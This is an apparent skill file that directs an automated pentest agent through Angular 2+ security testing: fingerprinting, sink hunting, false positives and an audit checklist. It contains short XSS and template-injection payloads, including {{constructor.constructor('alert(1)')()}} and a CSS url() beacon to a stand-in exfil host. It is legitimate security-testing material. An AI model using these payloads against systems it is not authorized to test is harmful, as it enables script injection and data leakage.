---
name: angular
description: Angular (Google's TypeScript client-side framework, v2+ — not AngularJS 1.x). technology-agent is pointed here when recon fingerprints Angular. Sink/coding-flaw oriented: bypassSecurityTrust* XSS, client-side template injection (CSTI), ElementRef/Renderer2/jQuery DOM sinks, open-redirect sinks, and source-map exposure.
---

# Angular (client-side TypeScript framework, v2+)

Angular is Google's TypeScript front-end framework. It sanitizes/encodes data **by default**, so
generic XSS is genuinely hard to land — the exploitable bugs are almost always where a developer
*opted out* of that protection (a `bypassSecurityTrust*` call, a raw DOM/jQuery sink, a
`Renderer2.setProperty`) or where a template evaluates user input (CSTI). So this skill is
**sink-oriented**: find the places the default protection was bypassed, not a broad payload spray.

> This is Angular 2+ (component/`ng-version`), **not** AngularJS 1.x (`ng-app`, the classic
> `{{}}` sandbox-escape sink) — different framework, different bugs. Confirm which one first.
> Organized from a provided source (HackTricks Angular / "Angular Security: The Definitive Guide").

## Fingerprint / Confirm It's Really This

- **`ng-version="X.Y.Z"`** attribute on the root element (e.g. `<app-root ng-version="17.3.0">`) —
  confirms Angular 2+ and gives the version directly.
- **Angular-emitted DOM attributes**: `_ngcontent-*`, `_nghost-*` on rendered elements.
- **Bundle names**: `main.[hash].js` / `[id].main.js`, `runtime.js`, `polyfills.js`,
  `styles.[hash].css`, and `zone.js`.
- **Source maps**: the compiled `[id].main.js` may end with `//# sourceMappingURL=[id].main.js.map`.
  Angular's default build config enables source maps for scripts and does **not** hide them
  (`"sourceMap": { "scripts": true, "hidden": false }`), so the `.map` is often fetchable →
  reconstructs the original TypeScript. If disabled/hidden, analyze the compiled JS manually for
  anti-security patterns instead.

## Technology-Specific Attack Surface

Because default output is sanitized, the surface is the **opt-out points** — hunt these in the
compiled `main.js` (and source maps if present), then find which take user input:

- **Sanitizer bypasses**: `bypassSecurityTrustHtml|Url|ResourceUrl|Script|Style` calls.
- **HTML sinks**: `[innerHTML]`, `[outerHTML]`, iframe `[srcdoc]` bindings.
- **Angular DOM classes**: `ElementRef.nativeElement`, `Renderer2.setAttribute()` /
  `Renderer2.setProperty()`.
- **jQuery** (when bundled): `.html()`, `$.parseHTML()`.
- **Raw DOM**: `document.write()`, `document.createElement()`+append.
- **Template evaluation** (CSTI): user input concatenated into a component `template`/inline
  template, or `{{ }}` interpolation of attacker-influenced expressions.
- **Redirect sinks**: `window.location.href|assign|replace`, `window.open`,
  `document.location.*`, `@Inject(DOCUMENT) document.location.*`.

## Known Weakness Classes (coding flaws / sinks)

*(This framework's risk here is developer misuse, not version-gated CVEs — version mainly matters
for source-map defaults. Match each to the project's generic class for validation/reporting.)*

### 1. `bypassSecurityTrust*` — sanitizer opt-out → XSS / injection
Angular exposes five methods to mark a value trusted for a context; feeding **untrusted input** to
any of them removes the protection:
- `bypassSecurityTrustUrl` → `javascript:alert()` in an `[href]` executes on click.
- `bypassSecurityTrustResourceUrl` → attacker `[src]` for `<iframe>`/`<script src>` (RESOURCE_URL,
  code-loading context).
- `bypassSecurityTrustHtml` → HTML with event handlers (`<svg onclick=...>`) renders live. (Inserted
  `<script>` won't run via innerHTML, but `on*` handlers do.)
- `bypassSecurityTrustScript` → marked JS; **behavior is unpredictable** — the source couldn't get
  template JS to execute this way, so don't over-claim it.
- `bypassSecurityTrustStyle` → CSS injection, e.g. `background-image: url(https://exfil/…)` fires an
  outbound request (data exfil from a `[style]` binding).
Also: using the **wrong `SecurityContext`** in a manual `sanitize()` (e.g. `SecurityContext.URL` on
HTML content) leaves dangerous HTML unsanitized → XSS.

### 2. HTML injection (not XSS) via `innerHTML` / `outerHTML` / `srcdoc`
Binding user input to these **interprets HTML but is sanitized with `SecurityContext.HTML`** — so
HTML injection is possible (layout/phishing) but script execution is **not**, *unless* combined with
a `bypassSecurityTrustHtml`. Don't file it as XSS when it's only markup injection.

### 3. Client-Side Template Injection (CSTI)
When user input reaches a template expression, Angular evaluates it. Angular escapes chars that look
like template syntax (`< > ' " ``), so exploitation uses JS string-constructor tricks to avoid
blacklisted chars, e.g.:
```
{{constructor.constructor('alert(1)')()}}
```
`constructor` reaches the Object constructor → String constructor → arbitrary code. **SSR (Angular
Universal)** uses the same template language, so the same injection applies server-side; third-party
engines (Pug, Handlebars) add their own template-injection surface.

### 4. XSS via DOM classes / jQuery
- `ElementRef.nativeElement.appendChild(script)` — direct DOM, no protection.
- `Renderer2.setAttribute(el,'onerror','alert(1)')` and `Renderer2.setProperty(el,'innerHTML',…)` —
  **no XSS-prevention** on these two. (setStyle/createComment/setValue had no valid vector in source.)
- jQuery `.html("<script>…")` executes; `$.parseHTML()` won't run `<script>` unless
  `keepScripts=true`, but `<img onerror>` still fires.

### 5. Open redirect (DOM sinks) — and the false leads
Attacker-controlled `window.location.href|assign|replace`, `window.open`, and
`@Inject(DOCUMENT) document.location.*` are open-redirect (and `javascript:` DOM-XSS) sinks.
**Not exploitable** (documented dead-ends — don't waste time): Angular `Location` service
(`go/replaceState/prepareExternalUrl` prepend the base → stay in-domain) and `Router`
(`navigate/navigateByUrl/redirectTo` stay in the app's domain).

### 6. Source-map / compiled-JS exposure
Default build ships readable source maps → full TypeScript recovery, easing discovery of all of the
above. Info-disclosure in its own right and a force-multiplier for the rest.

## Testing Techniques

1. **Fingerprint + version** (`ng-version`), and **grab `main.[hash].js` and its `.map`** if served.
2. **Grep the compiled JS / source map for the sinks** in `wordlists/angular_sinks.txt`
   (`bypassSecurityTrust`, `innerHTML`, `nativeElement`, `setProperty`, `\.html(`, `parseHTML`,
   `location.href`, `window.open`, …). Each hit is a lead; trace whether user input reaches it.
3. **Map user input → sink**: for each sink taking attacker-influenced data, test the matching
   payload (XSS via the bypass/DOM/jQuery sink; CSTI `{{constructor.constructor(...)()}}`; redirect
   value on a `location.*` sink). Confirm execution in a real browser via the `agent-browser` skill —
   Angular XSS often needs DOM/event context a raw HTTP diff won't show.
4. **When source is available** (repo or recovered map), run the checklist below as a review.

## False Positives

- **Default is safe** — plain `{{ }}` interpolation and `[property]` binding auto-encode/sanitize;
  don't report a payload that comes back `&lt;script&gt;` as XSS.
- **HTML injection ≠ XSS** (innerHTML/outerHTML/srcdoc without a trust-bypass) — different, lower
  severity.
- **`bypassSecurityTrustScript`** — unpredictable/often non-executing; don't claim RCE-in-template
  from it without a working PoC.
- **`Renderer2.setStyle/createComment/setValue`** and the **`Location`/`Router`** redirect APIs are
  documented dead-ends — no valid vector. Don't file these.
- **Angular is client-side** — it's *not expected* to provide server-side protection; a server-side
  bug behind an Angular front-end belongs to its own class, not "Angular".

## Impact & Reporting Notes

Impact is client-side: **XSS** (via sanitizer bypass, DOM/`Renderer2`/jQuery sinks, or CSTI),
**HTML injection**, **open redirect** / `javascript:` DOM-XSS, and **source disclosure** via maps.
Reporting:
- Show the **sink + the user-input path into it**, and prove execution in-browser (not just the
  reflected string). Name the exact method (`bypassSecurityTrustHtml`, `Renderer2.setProperty`, …).
- Cross-reference the generic class for validation/reporting standard: XSS →
  `../../vulnerabilities/` XSS class, open redirect → `../../vulnerabilities/open_redirect/`,
  CSTI → the template-injection/SSTI class. This file is the *entry point*; the generic class files
  carry the validation bar.

## Quick-Audit Checklist (from source)

- [ ] Treated as client-side only — **no** reliance on Angular for server-side protection.
- [ ] Source map for scripts is **disabled** in project config.
- [ ] Untrusted input is always interpolated/sanitized before use in templates.
- [ ] User has **no control** over server-side or client-side templates (CSTI).
- [ ] Untrusted input is sanitized with the **correct security context** before being trusted.
- [ ] `bypassSecurity*` methods are **not** used with untrusted input.
- [ ] Untrusted input is **not** passed to `ElementRef`, `Renderer2`, `Document`, or jQuery/DOM sinks.

---

Supporting files alongside this README:
- `wordlists/angular_sinks.txt` — grep patterns for the opt-out sinks to hunt in compiled JS
- `wordlists/angular_fingerprints.txt` — markers to confirm Angular 2+ and get the version
- `payloads/csti.txt` — client-side template-injection payload(s)
- `payloads/bypass_trust_examples.txt` — per-`bypassSecurityTrust*` example values

`technology-agent` reads this file first, then uses these directly via `Bash`.
